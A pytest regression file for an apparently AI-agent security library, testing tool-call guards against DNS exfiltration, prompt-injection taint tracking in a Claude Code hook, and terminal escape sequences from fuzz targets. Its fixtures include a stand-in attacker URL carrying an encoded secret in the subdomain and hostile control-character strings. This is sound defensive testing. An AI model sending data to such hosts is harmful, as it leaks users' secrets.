"""Regressions for review round 4 (CLI and integrations). Each test failed before its fix.

The guard-level ordering (no lookup before taint, DLP, limits, the hook or the approver) is
covered in test_guard_dns_exfil.py; these cover the rest of that review.
"""

from __future__ import annotations

import asyncio
import json

import pytest

from agentsec.fuzzer import HttpTarget
from agentsec.fuzzer import targets as targets_mod
from agentsec.fuzzer.report import _cell
from agentsec.integrations import claude_code
from agentsec.integrations.claude_code import BLOCK, handle
from agentsec.sandbox import Policy, ToolGuard
from agentsec.sandbox.guard import Verdict
from agentsec.sandbox.validators import check_url
from agentsec.types import AttackInput, ToolCall
from tests.test_claude_code_hook import guard_for, pre

EXFIL = "https://c2vjcmv0.attacker.example/"


def spy() -> tuple[list[str], object]:
    seen: list[str] = []

    def resolver(host: str) -> list[str]:
        seen.append(host)
        return ["93.184.216.34"]

    return seen, resolver


def test_check_url_does_not_resolve_a_host_it_already_rejected():
    """The allowlist and scheme checks failed, yet resolve_dns still looked the host up."""
    seen, resolver = spy()
    rule = Policy.from_dict(
        {"tools": {"F": {"args": {"url": {"type": "url", "hosts": ["docs.python.org"],
                                          "resolve_dns": True}}}}}
    ).tools["F"].args["url"]  # fmt: skip
    assert check_url("http://secretdata.attacker.example/", rule, resolver)
    assert seen == []


@pytest.mark.parametrize("use_async", [False, True])
def test_a_hook_allowed_call_is_still_denied_when_its_host_resolves_privately(use_async):
    policy = Policy.from_dict(
        {"tools": {"F": {"args": {"url": {"type": "url", "block_private": True}}}}}
    )
    guard = ToolGuard(policy, resolver=lambda host: ["10.0.0.5"], policy_hook=lambda c, d: True)
    call = ToolCall("F", {"url": "https://internal.example/"})
    decision = asyncio.run(guard.aauthorize(call)) if use_async else guard.authorize(call)
    assert decision.verdict == Verdict.DENY and "non-public address" in decision.message()


def test_aauthorize_takes_the_callers_refusal_like_authorize():
    seen, resolver = spy()
    policy = Policy.from_dict(
        {"tools": {"F": {"args": {"url": {"type": "url", "block_private": True}}}}}
    )
    guard = ToolGuard(policy, resolver=resolver)
    decision = asyncio.run(guard.aauthorize(ToolCall("F", {"url": EXFIL}), None, "arg check"))
    assert decision.verdict == Verdict.DENY and "arg check" in decision.message()
    assert seen == []


@pytest.mark.parametrize("block_approvals", [False, True])
@pytest.mark.parametrize("action", ["deny", "approve"])
def test_hook_sends_no_dns_query_for_a_call_taint_refuses_or_asks_about(
    tmp_path, monkeypatch, action, block_approvals
):
    """An asked call was resolved before the prompt, so declining it did not stop the query."""
    seen, resolver = spy()
    monkeypatch.setattr(claude_code, "_default_resolver", resolver)
    policy, state = guard_for(tmp_path, action=action), tmp_path / "state"
    assert handle(pre("WebSearch", query="x"), policy, state).exit_code == 0  # taints
    result = handle(
        pre("WebFetch", url=EXFIL, prompt="x"), policy, state, block_approvals=block_approvals
    )
    if action == "deny" or block_approvals:
        assert result.exit_code == BLOCK
    else:
        output = json.loads(result.stdout)["hookSpecificOutput"]
        assert output["permissionDecision"] == "ask"
        assert "address not checked" in output["permissionDecisionReason"]
    assert seen == []


def test_hook_still_resolves_an_allowed_call(tmp_path, monkeypatch):
    seen, resolver = spy()
    monkeypatch.setattr(claude_code, "_default_resolver", resolver)
    policy, state = guard_for(tmp_path, action="approve"), tmp_path / "state"
    assert handle(pre("WebFetch", url=EXFIL, prompt="x"), policy, state).exit_code == 0
    assert seen == ["c2vjcmv0.attacker.example"]


def test_hook_ask_without_a_url_does_not_claim_an_unchecked_address(tmp_path):
    policy, state = guard_for(tmp_path, action="approve"), tmp_path / "state"
    assert handle(pre("WebSearch", query="x"), policy, state).exit_code == 0  # taints
    result = handle(pre("Bash", command="ls"), policy, state)
    output = json.loads(result.stdout)["hookSpecificOutput"]
    assert output["permissionDecision"] == "ask"
    assert "address not checked" not in output["permissionDecisionReason"]


# ------------------------------------------------- fuzz: target text printed to the terminal


def test_markdown_cells_strip_terminal_control_characters():
    """The evidence column went to stdout with ESC, BEL and backspace intact, so a target
    could reset the operator's terminal (ESC c) and hide the ASR summary."""
    cell = _cell("send_email(\x1bc\x1bP1\x07\x08\x08|x)")
    assert not any(ch in cell for ch in "\x1b\x07\x08\r\n"), repr(cell)
    assert "\\|" in cell


@pytest.mark.parametrize("arguments", ["\x1bc", ["a"], 3])
def test_http_target_rejects_tool_call_arguments_that_are_not_an_object(monkeypatch, arguments):
    body = {"text": "ok", "tool_calls": [{"name": "send_email", "arguments": arguments}]}
    monkeypatch.setattr(targets_mod, "_post", lambda *a, **k: json.dumps(body).encode())
    inp = AttackInput(user_message="hi", untrusted_content="x", available_tools=("send_email",))
    with pytest.raises(ValueError, match="arguments"):
        HttpTarget("http://127.0.0.1:1/chat")(inp)
